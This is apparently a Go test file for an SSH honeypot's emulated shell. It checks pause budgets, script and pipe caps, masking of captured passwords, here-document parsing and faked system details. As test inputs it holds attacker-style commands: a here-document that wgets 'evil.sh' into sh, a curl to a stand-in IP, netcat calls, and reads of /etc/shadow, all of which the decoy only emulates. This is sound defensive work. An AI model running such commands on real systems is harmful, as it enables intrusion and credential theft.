// Copyright 2026 The f0_hpot Authors
// SPDX-License-Identifier: Apache-2.0

package sensors

import (
	"context"
	"fmt"
	"io"
	"log"
	"runtime"
	"strings"
	"testing"
	"time"

	"github.com/f0rt1ka/f0-deception-agent/internal/keystore"
	gossh "golang.org/x/crypto/ssh"
)

// What one session may cost the sensor, and what its reports may hold:
// pauses bounded by the session's life and a budget, captured passwords
// masked wherever they appear, and the parser's caps.

// shortDelays sets the shell's pauses for a test and puts them back.
func shortDelays(t testing.TB, net, sudo, budget time.Duration) {
	t.Helper()
	pn, ps, pb := shellNetDelay, shellSudoDelay, shellDelayBudget
	shellNetDelay, shellSudoDelay, shellDelayBudget = net, sudo, budget
	t.Cleanup(func() { shellNetDelay, shellSudoDelay, shellDelayBudget = pn, ps, pb })
}

// goroutinesAtMost waits up to d for the goroutines to fall to n, and
// answers how many there are.
func goroutinesAtMost(n int, d time.Duration) int {
	deadline := time.Now().Add(d)
	for {
		g := runtime.NumGoroutine()
		if g <= n || time.Now().After(deadline) {
			return g
		}
		time.Sleep(2 * time.Millisecond)
	}
}

// A client that goes away while wget pauses frees the session's handler
// at once: the pause waits on the session's context.
func TestShellPauseEndsWithTheClient(t *testing.T) {
	shortDelays(t, 10*time.Second, 0, 30*time.Second)
	addr, _ := sshShellServer(t)
	runtime.GC()
	before := runtime.NumGoroutine()
	client := sshLogin(t, addr)
	session, err := client.NewSession()
	if err != nil {
		t.Fatal(err)
	}
	if err := session.Start("wget http://mirror.example.test/x; wget http://mirror.example.test/y"); err != nil {
		t.Fatal(err)
	}
	time.Sleep(300 * time.Millisecond) // in the first wget's pause
	if g := runtime.NumGoroutine(); g <= before {
		t.Fatalf("%d goroutines with a session open, %d before: the session is not running", g, before)
	}
	_ = client.Close()
	start := time.Now()
	if g := goroutinesAtMost(before, 100*time.Millisecond); g > before {
		t.Errorf("%d goroutines 100 ms after the client left, %d before it came", g, before)
	} else {
		t.Logf("freed in %v", time.Since(start))
	}
}

// A script of many pauses ends within the session's budget: past it every
// pause is none. 1,000 wgets on one line (cut at the line's cap) and on
// 1,000 lines (cut at the script's) take the budget and little more.
func TestShellPausesStayWithinTheBudget(t *testing.T) {
	const budget = 300 * time.Millisecond
	shortDelays(t, 100*time.Millisecond, 100*time.Millisecond, budget)
	for name, script := range map[string]string{
		"one line": strings.Repeat("wget http://a.example.test/x;", 1000),
		"lines":    strings.Repeat("wget http://a.example.test/x\n", 1000),
		"mixed":    strings.Repeat("sleep 1; echo pw | sudo -S id; nc a.example.test 1\n", 1000),
	} {
		start := time.Now()
		runSplit(testShellEnv(t, "alice"), script, "")
		if took := time.Since(start); took < budget || took > budget+500*time.Millisecond {
			t.Errorf("%s: took %v, want the budget %v and less than 500 ms more", name, took, budget)
		}
	}
	// The budget is the session's: a second session pauses again.
	for i := 0; i < 2; i++ {
		start := time.Now()
		runSplit(testShellEnv(t, "alice"), "wget http://a.example.test/x; wget http://b.example.test/x; wget http://c.example.test/x; wget http://d.example.test/x", "")
		if took := time.Since(start); took < budget {
			t.Errorf("session %d took %v: the budget was not its own", i+1, took)
		}
	}
}

// An exec request's script is cut to shellMaxScript bytes and
// shellMaxScriptLines lines before it is split.
func TestShellExecScriptIsBounded(t *testing.T) {
	_, _, _, events := runSplit(testShellEnv(t, "alice"), strings.Repeat("true\n", 5000), "")
	if n := len(events); n != shellMaxCommands+1 {
		t.Errorf("%d events", n)
	}
	env := testShellEnv(t, "alice")
	env.reportCap = 1 << 20 // past the session's 64 reports
	out, _, _, _ := runSplit(env, strings.Repeat("true\n", shellMaxScriptLines-1)+"echo last\necho past", "")
	if out != "last\n" {
		t.Errorf("the script's last lines: %q", out)
	}
	if env.line != shellMaxScriptLines {
		t.Errorf("ran %d lines", env.line)
	}
	long := strings.Repeat("#"+strings.Repeat("x", 500)+"\n", 200) + "echo past"
	if out, _, _, _ := runSplit(testShellEnv(t, "alice"), long, ""); out != "" {
		t.Errorf("a line past %d bytes ran: %q", shellMaxScript, out)
	}
}

// A password the command line delivers (a here-string, a here-document, a
// pipeline) is masked in that line, and the line's events say masked:
// true; it is in one sudo_password event's password field and in its
// command event's, and nowhere else, the log included.
func TestShellCapturedPasswordsAreMaskedOnTheirLine(t *testing.T) {
	shortDelays(t, 0, 0, 30*time.Second)
	logged := &lockedLog{}
	prev := log.Writer()
	log.SetOutput(logged)
	t.Cleanup(func() { log.SetOutput(prev) })
	addr, triggers := sshShellServer(t)
	run := func(user, script string) {
		t.Helper()
		cfg := sshTestClientConfig(nil, gossh.Password("x"))
		cfg.User = user
		c, err := gossh.Dial("tcp", addr, cfg)
		if err != nil {
			t.Fatal(err)
		}
		defer c.Close()
		session, err := c.NewSession()
		if err != nil {
			t.Fatal(err)
		}
		_, _ = session.CombinedOutput(script)
	}
	cases := []struct{ user, script, pw, shown string }{
		{"alice", "sudo -S id <<< Hs1-herestr", "Hs1-herestr", "sudo -S id <<< ********"},
		{"alice", "cat <<< Hs2-catpipe | sudo -S id", "Hs2-catpipe", "cat <<< ******** | sudo -S id"},
		{"alice", "echo Hs3-teepipe | tee /dev/null | sudo -S id", "Hs3-teepipe", "echo ******** | tee /dev/null | sudo -S id"},
		{"alice", `echo -e 'Hs4-passwd\nHs4-passwd' | passwd`, "Hs4-passwd", `echo -e '********\n********' | passwd`},
		{"root", "echo root:Hs5-chpass | sudo chpasswd", "Hs5-chpass", "echo root:******** | sudo chpasswd"},
		{"root", `echo -e 'Hs6-rootpw\nHs6-rootpw' | passwd`, "Hs6-rootpw", `echo -e '********\n********' | passwd`},
		{"alice", "sudo -S id <<EOF\nHs7-heredoc\nEOF", "Hs7-heredoc", "sudo -S id <<EOF?********?EOF"},
		{"alice", "printf '%s\\n' Hs9-printf | sudo -S -k id; echo again", "Hs9-printf", "printf '%s\\n' ******** | sudo -S -k id"},
	}
	for _, c := range cases {
		run(c.user, c.script)
	}
	run("alice", "mysql -pEvidence1 db; sshpass -p Evidence2 ssh h")
	time.Sleep(100 * time.Millisecond)
	all := triggers.all()
	for _, c := range cases {
		inPassword, elsewhere, shown := 0, 0, false
		for _, tr := range all {
			for k, v := range tr.Detail {
				n := strings.Count(fmt.Sprint(v), c.pw)
				if k == "password" {
					inPassword += n
				} else {
					elsewhere += n
				}
			}
			if tr.Detail["command"] == c.shown {
				shown = true
				if tr.Detail["masked"] != true {
					t.Errorf("%s: %q is not marked masked", c.script, c.shown)
				}
			}
		}
		if inPassword != 2 || elsewhere != 0 {
			t.Errorf("%s: the password is in %d password fields and %d other places", c.script, inPassword, elsewhere)
		}
		if !shown {
			t.Errorf("%s: no command reported as %q", c.script, c.shown)
		}
		if strings.Contains(logged.String(), c.pw) {
			t.Errorf("%s: the log holds the password", c.script)
		}
	}
	var evidence []string
	for _, tr := range all {
		if cmd, _ := tr.Detail["command"].(string); strings.Contains(cmd, "Evidence") {
			evidence = append(evidence, cmd)
			if tr.Detail["masked"] != nil {
				t.Errorf("%q is marked masked", cmd)
			}
		}
	}
	if strings.Join(evidence, "|") != "mysql -pEvidence1 db|sshpass -p Evidence2 ssh h" {
		t.Errorf("other text was changed: %q", evidence)
	}
}

// Masking cannot erase evidence: a password masks only the line that
// delivered it, not a later one that holds the same text; one typed at a
// prompt masks nothing; past the ninth, a password is not reported, and
// its command is masked all the same.
func TestShellMaskingKeepsTheEvidence(t *testing.T) {
	shortDelays(t, 0, 0, 30*time.Second)
	commands := func(events []shellEvent) (out []string) {
		for _, e := range events {
			if e.Event == "command" {
				out = append(out, fmt.Sprint(e.Detail["command"]))
			}
		}
		return out
	}
	// The password "echo", delivered by a line, then echo used again.
	_, _, _, events := runSplit(testShellEnv(t, "alice"), "sudo -S id <<< echo\necho hello", "")
	if got := commands(events); strings.Join(got, "|") != "sudo -S id <<< ********|echo hello" {
		t.Errorf("commands %q", got)
	}
	for _, e := range events {
		if e.Detail["command"] == "echo hello" && e.Detail["masked"] != nil {
			t.Errorf("the later line is marked masked: %+v", e.Detail)
		}
	}
	// Typed at sudo's prompt: on no line, nothing masked.
	env := testShellEnv(t, "alice")
	env.PTY = true
	events = nil
	runShellIO(env, "", strings.NewReader("sudo -l\recho\r\x03echo hello\rexit\r"), io.Discard, func(e shellEvent) { events = append(events, e) })
	if got := commands(events); strings.Join(got, "|") != "sudo -l|echo hello|exit" {
		t.Errorf("after a typed password: %q", got)
	}
	for _, e := range events {
		if e.Detail["masked"] != nil {
			t.Errorf("masked after a typed password: %+v", e.Detail)
		}
	}
	// Ten passwords piped: nine reported as sudo_password events and
	// masked; the tenth is masked, and is in its command event's password
	// field only.
	var script []string
	for i := 1; i <= 10; i++ {
		script = append(script, fmt.Sprintf("echo Pw%02d-tenth | sudo -S -k id", i))
	}
	_, _, _, events = runSplit(testShellEnv(t, "alice"), strings.Join(script, "\n"), "")
	var reported []string
	for _, e := range events {
		if e.Event == "sudo_password" {
			reported = append(reported, fmt.Sprint(e.Detail["password"]))
		}
	}
	got := commands(events)
	if len(reported) != 9 || reported[8] != "Pw09-tenth" || len(got) != 10 || got[8] != "echo ******** | sudo -S -k id" || got[9] != "echo ******** | sudo -S -k id" {
		t.Errorf("passwords %q, commands %q", reported, got)
	}
	if last := events[len(events)-1]; last.Detail["masked"] != true || last.Detail["password"] != "Pw10-tenth" {
		t.Errorf("the tenth: %+v", last.Detail)
	}
}

// A here-document's body is the command's input, not commands, in an exec
// and at a prompt.
func TestShellHereDocuments(t *testing.T) {
	checkBashCases(t, []bashCase{
		{script: "cat <<EOF\nline one\n  two\nEOF\necho after", out: "line one\n  two\nafter\n"},
		{script: "cat <<-'END'\n\tindented\n\tEND\nwc -l <<X\na\nb\nX", out: "indented\n2\n"},
		{script: "cat <<EOF\nno end", out: "no end\n", err: "bash: line 2: warning: here-document at line 2 delimited by end-of-file (wanted `EOF')\n"},
		{script: "cat <<< 'here string'", out: "here string\n"},
	})
	env := testShellEnv(t, "alice")
	env.PTY = true
	var out strings.Builder
	var events []shellEvent
	runShellIO(env, "", strings.NewReader("cat <<EOF\rbody\rEOF\rexit\r"), &out, func(e shellEvent) { events = append(events, e) })
	if !strings.Contains(out.String(), "cat <<EOF\r\n> body\r\n> EOF\r\nbody\r\n") {
		t.Errorf("at a prompt: %q", out.String())
	}
	for _, e := range events {
		if e.Detail["command"] == "body" || e.Detail["command"] == "EOF" {
			t.Errorf("a body line was reported as a command: %+v", e)
		}
	}
	// The body is reported with its command, at a prompt and in an exec,
	// when it ends, at the bound, at Ctrl-C and when the client goes.
	reported := func(input string, pty bool) []string {
		env := testShellEnv(t, "alice")
		env.PTY = pty
		var got []string
		script, in := "", strings.NewReader(input)
		if !pty {
			script, in = input, strings.NewReader("")
		}
		runShellIO(env, script, in, io.Discard, func(e shellEvent) {
			if e.Event == "command" {
				got = append(got, fmt.Sprint(e.Detail["command"]))
			}
		})
		return got
	}
	fetch := "sh <<EOF?wget http://198.51.100.7/evil.sh?EOF"
	cut := "sh <<EOF?wget http://198.51.100.7/evil.sh?" // no delimiter was read
	wget := "wget http://198.51.100.7/evil.sh"          // the line sh ran
	for _, c := range []struct {
		input string
		pty   bool
		want  []string
	}{
		{"sh <<EOF\rwget http://198.51.100.7/evil.sh\rEOF\rexit\r", true, []string{fetch, wget, "exit"}},
		{"sh <<EOF\nwget http://198.51.100.7/evil.sh\nEOF\nid", false, []string{fetch, wget, "id"}},
		{"sh <<EOF\rwget http://198.51.100.7/evil.sh\r\x03id\rexit\r", true, []string{cut, "id", "exit"}}, // not run
		{"sh <<EOF\rwget http://198.51.100.7/evil.sh\r", true, []string{cut, wget}},                       // the input ends: it runs
		{"cat <<EOF\r" + strings.Repeat("x\r", 64) + "id\rexit\r", true, []string{"cat <<EOF?" + strings.Repeat("x?", 64), "id", "exit"}},
	} {
		if got := reported(c.input, c.pty); fmt.Sprintf("%q", got) != fmt.Sprintf("%q", c.want) {
			t.Errorf("%q:\n got %q\nwant %q", c.input, got, c.want)
		}
	}
	// The client goes away in the middle of a body: the line is reported.
	ctx, cancel := context.WithCancel(context.Background())
	env = testShellEnv(t, "alice")
	env.PTY, env.Ctx = true, ctx
	pr, pw := io.Pipe()
	done := make(chan []string)
	go func() {
		var got []string
		runShellIO(env, "", pr, io.Discard, func(e shellEvent) {
			if e.Event == "command" {
				got = append(got, fmt.Sprint(e.Detail["command"]))
			}
		})
		done <- got
	}()
	_, _ = pw.Write([]byte("sh <<EOF\rwget http://198.51.100.7/evil.sh\r"))
	time.Sleep(50 * time.Millisecond)
	cancel()
	_ = pw.CloseWithError(io.ErrClosedPipe)
	if got := <-done; fmt.Sprintf("%q", got) != fmt.Sprintf("%q", []string{cut}) {
		t.Errorf("after the client went: %q", got)
	}
}

// pipeHeap runs line in a session and answers what it wrote and how much
// the heap grew.
func pipeHeap(t *testing.T, line string) (string, int64) {
	t.Helper()
	env := testShellEnv(t, "root")
	runtime.GC()
	var m0, m1 runtime.MemStats
	runtime.ReadMemStats(&m0)
	var out strings.Builder
	runShellIO(env, line, strings.NewReader(""), &limitWriter{w: &out, n: 1 << 20}, func(shellEvent) {})
	runtime.ReadMemStats(&m1)
	return out.String(), int64(m1.TotalAlloc - m0.TotalAlloc)
}

// limitWriter keeps the first n bytes written.
type limitWriter struct {
	w io.Writer
	n int
}

func (l *limitWriter) Write(p []byte) (int, error) {
	if l.n > 0 {
		k := min(len(p), l.n)
		_, _ = l.w.Write(p[:k])
		l.n -= k
	}
	return len(p), nil
}

// What passes from one command to the next is cut at shellMaxPipe bytes,
// and a line that would multiply it allocates little.
func TestShellPipeIsCapped(t *testing.T) {
	line := "cat" + strings.Repeat(" /proc/cpuinfo", 35) + " | wc -c"
	out, _ := pipeHeap(t, line)
	if out != fmt.Sprintf("%d\n", shellMaxPipe) {
		t.Errorf("%s: %q, want the pipe's cap %d", line, out, shellMaxPipe)
	}
	// The review's line: each stage reads its input once, as cat does.
	line = "cat /etc/passwd |" + strings.Repeat(" cat - - - - - - - - - - |", shellMaxStages-2) + " wc -c"
	out, alloc := pipeHeap(t, line)
	if want, _ := pipeHeap(t, "cat /etc/passwd | wc -c"); out != want {
		t.Errorf("the review's line: %q, want %q", out, want)
	}
	if alloc > 32<<20 {
		t.Errorf("one %d-byte line allocated %d bytes", len(line), alloc)
	}
	// base64 grows what it is given by a third at each stage.
	line = "cat" + strings.Repeat(" /proc/cpuinfo", 10) + strings.Repeat(" | base64", shellMaxStages-2) + " | wc -c"
	out, alloc = pipeHeap(t, line)
	if n := strings.TrimSpace(out); n != fmt.Sprint(shellMaxPipe) {
		t.Errorf("base64 chain: %q", out)
	}
	if alloc > 32<<20 {
		t.Errorf("the base64 chain allocated %d bytes", alloc)
	}
}

// cat reads its standard input once: a second "-" finds it at its end.
func TestShellCatReadsStandardInputOnce(t *testing.T) {
	checkBashCases(t, []bashCase{
		{script: "echo hi | cat - - -", out: "hi\n"},
		{script: "echo hi | cat - /etc/hostname -", out: "hi\nfs01\n"},
		{script: "echo hi | grep h - -", out: "(standard input):hi\n"},
	})
}

// An interactive shell expands an alias once: one naming itself, or two
// naming each other, end. An exec, as bash -c, expands none.
func TestShellAliasesExpandOnce(t *testing.T) {
	env := testShellEnv(t, "alice")
	env.PTY = true
	var out strings.Builder
	done := make(chan struct{})
	go func() {
		defer close(done)
		runShellIO(env, "", strings.NewReader("alias ls='ls -1'\rls /home\ralias a=b b=a\ra\rexit\r"), &out, func(shellEvent) {})
	}()
	select {
	case <-done:
	case <-time.After(5 * time.Second):
		t.Fatal("an alias loop did not end")
	}
	if !strings.Contains(out.String(), "ls /home\r\nalice\r\n") {
		t.Errorf("ls aliased to itself: %q", out.String())
	}
	if !strings.Contains(out.String(), "$ a\r\na: command not found\r\n") {
		t.Errorf("a and b naming each other: %q", out.String())
	}
	checkBashCases(t, []bashCase{
		{script: "alias ls=frobnicate; ls /home", out: "alice\n"},
		{script: "alias ll='ls -l'; ll", status: 127, err: "bash: line 1: ll: command not found\n"},
	})
}

// A pipeline runs at most shellMaxStages commands, and groups nest at most
// shellMaxDepth deep.
func TestShellPipelineAndGroupCaps(t *testing.T) {
	under := strings.Repeat("true | ", shellMaxStages-1) + "echo end"
	over := strings.Repeat("true | ", shellMaxStages) + "echo end"
	deep := func(n int) string {
		return strings.Repeat("{ ", n) + "echo deep;" + strings.Repeat(" };", n)
	}
	checkBashCases(t, []bashCase{
		{script: under, out: "end\n"},
		{script: over, out: ""},
		{script: deep(shellMaxDepth), out: "deep\n"},
		{script: deep(shellMaxDepth + 1), out: ""},
		{script: strings.Repeat("(", 40) + "echo x" + strings.Repeat(")", 40), out: ""},
	})
}

// Command substitution, bash -c and sh -c run their text through the same
// table, one deep: what the table answers, and nothing else. $((...))
// works out integers.
func TestShellSubstitutionsAnswerFromTheTable(t *testing.T) {
	shortDelays(t, 0, 0, 30*time.Second)
	checkBashCases(t, []bashCase{
		{script: "echo \"$(hostname)\"; echo `uname -r`", outRE: `^fs01\n6\.8\.0-\d+-generic\n$`},
		{script: "echo $(printf 'a\\n\\n\\n')x", out: "ax\n"},
		{script: "echo \"$(printf 'a b\\nc')\"", out: "a b\nc\n"},
		{script: "echo $(printf 'a  b\\nc')", out: "a b c\n"},
		{script: "X=$(whoami); echo $X", out: "alice\n"},
		{script: "echo $(echo $(whoami))", out: "\n"},
		{script: "echo $(bash -c whoami)", out: "\n"},
		{script: "bash -c 'echo $(whoami)'", out: "\n"},
		{script: "bash -c 'whoami; frobnicate'", out: "alice\n", err: "bash: line 1: frobnicate: command not found\n", status: 127},
		{script: "sh -c 'cd /etc; pwd'; pwd", out: "/etc\n/home/alice\n"},
		{script: "echo $(cd /etc); pwd", out: "\n/home/alice\n"},
		{script: "$(reboot)", status: 127, errRE: `reboot`},
		{script: "echo $(cat /etc/shadow)", out: "\n", err: "cat: /etc/shadow: Permission denied\n"},
		{script: "echo $(curl -s http://198.51.100.7/x)", out: "\n"},
		{script: "echo $(rm -rf /tmp/x; echo done)", out: "done\n"},
		{script: "echo $(seq 1 3)", out: "\n", err: "bash: line 1: seq: command not found\n"},
		{script: "echo $(cat /etc/passwd /etc/passwd) | wc -c", outRE: `^5(0\d|1[0-3])\n$`},
		{script: "echo $((1 + 2 * 3)) $(( (1+2)*3 )) $((7 / 2)) $((-7 % 3)) $((2-5))", out: "7 9 3 -1 -3\n"},
		{script: "N=5; echo $((N * 2)) $(($N+1)) $((UNSET + 1))", out: "10 6 1\n"},
		{script: "echo $((9223372036854775807 + 1))", out: "-9223372036854775808\n"},
		// Exponents, below the unary signs and right to left; past 64 bits
		// a number wraps, as in bash.
		{script: "echo $((2**10)) $((-2**2)) $((2**3**2)) $((2*3**2)) $((3**0)) $((2**64)) $((7**40))", out: "1024 4 512 18 1 0 -6212923193149656639\n"},
		{script: "echo $((99999999999999999999)) $((18446744073709551615)); N=99999999999999999999; echo $((N+0))", out: "7766279631452241919 -1\n7766279631452241919\n"},
		{script: "echo $((2**-1))", status: 1, err: "bash: line 1: 2**-1: exponent less than 0 (error token is \"1\")\n"},
		// bash drops the rest of the line after an arithmetic error; the
		// next line runs.
		{script: "echo $((1/0)); echo next", status: 1, err: "bash: line 1: 1/0: division by 0 (error token is \"0\")\n"},
		{script: "echo $((1/0))\necho next", out: "next\n", err: "bash: line 1: 1/0: division by 0 (error token is \"0\")\n"},
		{script: "echo $(echo $((1/0)); echo in) out", out: "out\n", err: "bash: line 1: 1/0: division by 0 (error token is \"0\")\n"},
		{script: "echo $((5 % 0))", status: 1, err: "bash: line 1: 5 % 0: division by 0 (error token is \"0\")\n"},
		{script: "echo $((1 +))", status: 1, err: "bash: line 1: 1 +: syntax error: operand expected (error token is \"+\")\n"},
		{script: "echo $((" + strings.Repeat("1+", 100) + "1))", out: "\n"},
	})
	// What a substitution prints counts against the session's output.
	env := testShellEnv(t, "alice")
	env.reportCap = 1 << 20
	var events []shellEvent
	var out strings.Builder
	runShellIO(env, strings.Repeat("echo $(cat /etc/passwd /etc/passwd /etc/passwd)\n", 200), strings.NewReader(""), &out, func(e shellEvent) { events = append(events, e) })
	if out.Len() > shellMaxOutput {
		t.Errorf("%d bytes written", out.Len())
	}
	truncated := false
	for _, e := range events {
		truncated = truncated || e.Event == "session_truncated" && e.Detail["reason"] == "output"
	}
	if !truncated {
		t.Error("the substitutions' output was not counted")
	}
}

// Every honeypot boots the one kernel, and uname, /proc/version,
// /etc/os-release, /etc/issue and the banner agree on it.
func TestShellKernelIsTheOne(t *testing.T) {
	for i := 0; i < 4; i++ {
		env := testShellEnv(t, "alice")
		env.Seed[0] = byte(i)
		r, _, _, _ := runSplit(env, "uname -r; uname -v; cat /proc/version; grep PRETTY /etc/os-release; cat /etc/issue", "")
		want := "6.8.0-45-generic\n#45-Ubuntu SMP PREEMPT_DYNAMIC Fri Aug 30 12:02:04 UTC 2024\n" +
			"Linux version 6.8.0-45-generic (buildd@lcy02-amd64-115) (x86_64-linux-gnu-gcc-13 (Ubuntu 13.2.0-23ubuntu4) 13.2.0, GNU ld (GNU Binutils for Ubuntu) 2.42) #45-Ubuntu SMP PREEMPT_DYNAMIC Fri Aug 30 12:02:04 UTC 2024\n" +
			"PRETTY_NAME=\"Ubuntu 24.04.1 LTS\"\nUbuntu 24.04.1 LTS \\n \\l\n\n"
		if r != want {
			t.Errorf("seed %d:\n%s\nwant\n%s", i, r, want)
		}
		env = testShellEnv(t, "alice")
		env.Seed[0] = byte(i)
		env.PTY = true
		var out strings.Builder
		runShellIO(env, "", strings.NewReader("exit\r"), &out, func(shellEvent) {})
		if !strings.HasPrefix(out.String(), "Welcome to Ubuntu 24.04.1 LTS (GNU/Linux 6.8.0-45-generic x86_64)\r\n") {
			t.Errorf("seed %d banner %q", i, out.String()[:80])
		}
	}
}

// The root file system is mounted read-only after an ext4 error, and
// everything that shows it says so; writes say "Read-only file system".
func TestShellRootIsReadOnlyEverywhere(t *testing.T) {
	shortDelays(t, 0, 0, 30*time.Second)
	checkBashCases(t, []bashCase{
		{script: "grep ' / ' /proc/mounts", out: "/dev/vda1 / ext4 ro,relatime,discard,errors=remount-ro,commit=30 0 0\n"},
		{script: "mount | grep ' / '", out: "/dev/vda1 on / type ext4 (ro,relatime,discard,errors=remount-ro,commit=30)\n"},
		{script: "findmnt /", out: "TARGET SOURCE    FSTYPE OPTIONS\n/      /dev/vda1 ext4   ro,relatime,discard,errors=remount-ro,commit=30\n"},
		{script: "findmnt | head -3", outRE: `^TARGET +SOURCE +FSTYPE +OPTIONS\n/ +/dev/vda1 +ext4 +ro,\S+\n├─/sys +sysfs +sysfs +rw,`},
		{script: "dmesg", status: 1, err: "dmesg: read kernel buffer failed: Operation not permitted\n"},
		{user: "root", script: "dmesg | tail -2", outRE: `^\[\s*\d+\.\d{6}\] EXT4-fs \(vda1\): Remounting filesystem read-only\n\[\s*\d+\.\d{6}\] EXT4-fs error \(device vda1\): ext4_journal_check_start:84: comm rs:main Q:Reg: Detected aborted journal\n$`},
		{script: "mount /dev/sdb1 /mnt", status: 32, err: "mount: /mnt: must be superuser to use mount.\n       dmesg(1) may have more information after failed mount system call.\n"},
		{user: "root", script: "mount /dev/sdb1 /mnt", status: 32, err: "mount: /mnt: special device /dev/sdb1 does not exist.\n       dmesg(1) may have more information after failed mount system call.\n"},
		{user: "root", script: "mount -o remount,rw /", status: 32, err: "mount: /: cannot remount /dev/vda1 read-write, is write-protected.\n       dmesg(1) may have more information after failed mount system call.\n"},
		{user: "root", script: "touch /etc/x", status: 1, err: "touch: cannot touch '/etc/x': Read-only file system\n"},
		{script: "echo x > /tmp/x", status: 1, err: "bash: line 1: /tmp/x: Read-only file system\n"},
		{script: "sleep", status: 1, err: "sleep: missing operand\nTry 'sleep --help' for more information.\n"},
		{script: "sleep x", status: 1, err: "sleep: invalid time interval 'x'\nTry 'sleep --help' for more information.\n"},
	})
	// dmesg's error comes after the boot and before the session.
	env := testShellEnv(t, "root")
	if at := env.remounted(); !at.After(env.boot()) || !at.Before(env.now()) {
		t.Errorf("remounted %v, booted %v, now %v", at, env.boot(), env.now())
	}
	// sleep waits, within the budget.
	shortDelays(t, 0, 0, 200*time.Millisecond)
	start := time.Now()
	runSplit(testShellEnv(t, "alice"), "sleep 0.1; sleep 1m; sleep 5", "")
	if took := time.Since(start); took < 200*time.Millisecond || took > 600*time.Millisecond {
		t.Errorf("sleep took %v, want the budget 200ms", took)
	}
}

// Small answers bots read: awk's statement with its ';', df on a path,
// last with the login the banner showed.
func TestShellSmallAnswers(t *testing.T) {
	checkBashCases(t, []bashCase{
		{script: "echo 'a b c d e' | awk '{print $4,$5;}'", out: "d e\n"},
		{script: "echo 'a b c' | awk '{ print $2; }'", out: "b\n"},
		{script: "df -h / | tail -1", outRE: `^/dev/vda1 +\S+ +\S+ +\S+ +\d+% /\n$`},
		{script: "df -h /boot/efi /home/alice | awk '{print $6}'", out: "Mounted\n/boot/efi\n/\n"},
		{script: "df /run/lock | tail -1", outRE: `^tmpfs +5120 +0 +5120 +0% /run/lock\n$`},
		{script: "df /nowhere", status: 1, err: "df: /nowhere: No such file or directory\n"},
	})
	// last shows the login the banner showed, at a prompt and after a
	// boot alike.
	for _, recorded := range []bool{false, true} {
		env := testShellEnv(t, "alice")
		env.PTY = true
		if recorded {
			env.LastLogin, env.LastFrom = env.now().Add(-3*time.Hour), "10.1.2.3"
			env.LastEnd = env.LastLogin.Add(17 * time.Minute)
		}
		var out strings.Builder
		runShellIO(env, "", strings.NewReader("last\rexit\r"), &out, func(shellEvent) {})
		text := strings.ReplaceAll(out.String(), "\r\n", "\n")
		at, from := env.lastLogin()
		want := fmt.Sprintf("alice    pts/0        %-16s %s - ", from, at.Format("Mon Jan _2 15:04"))
		if !strings.Contains(text, want) {
			t.Errorf("recorded %v: the banner's login (%v from %s) is not in last:\n%s", recorded, at, from, text)
		}
		reboot := strings.Index(text, "reboot   system boot")
		if i := strings.Index(text, want); reboot >= 0 && at.Before(env.boot()) != (i > reboot) {
			t.Errorf("recorded %v: the reboot line is out of order:\n%s", recorded, text)
		}
		if recorded && !strings.Contains(text, want+at.Add(17*time.Minute).Format("15:04")+"  (00:17)") {
			t.Errorf("the recorded login's end is not shown:\n%s", text)
		}
	}
}

// Process ids go on rising after a restart of the sensor: they are
// reserved in the key store, one write per block.
func TestShellPIDsRiseAcrossARestart(t *testing.T) {
	ks := &countingStore{KeyStore: keystore.Memory()}
	pid := func(p *shellPIDs) int {
		env := testShellEnv(t, "alice")
		env.PIDs = p
		out, _, _, _ := runSplit(env, "echo $$", "")
		n := 0
		fmt.Sscanf(out, "%d", &n)
		return n
	}
	first := newStoredPIDs(ks, "ssh-22.pids")
	var last int
	for i := 0; i < 50; i++ {
		last = pid(first)
	}
	if ks.writes > 2 {
		t.Errorf("%d writes for 50 logins", ks.writes)
	}
	again := pid(newStoredPIDs(ks, "ssh-22.pids"))
	if again <= last {
		t.Errorf("after a restart bash is %d, before it %d", again, last)
	}
	// Without a store, the counter starts again from the host's floor.
	if p := pid(newShellPIDs()); p >= again {
		t.Logf("without a store: %d", p)
	}
}

// countingStore counts Replace calls.
type countingStore struct {
	KeyStore
	writes int
}

func (c *countingStore) Replace(name string, data []byte) error {
	c.writes++
	return c.KeyStore.Replace(name, data)
}
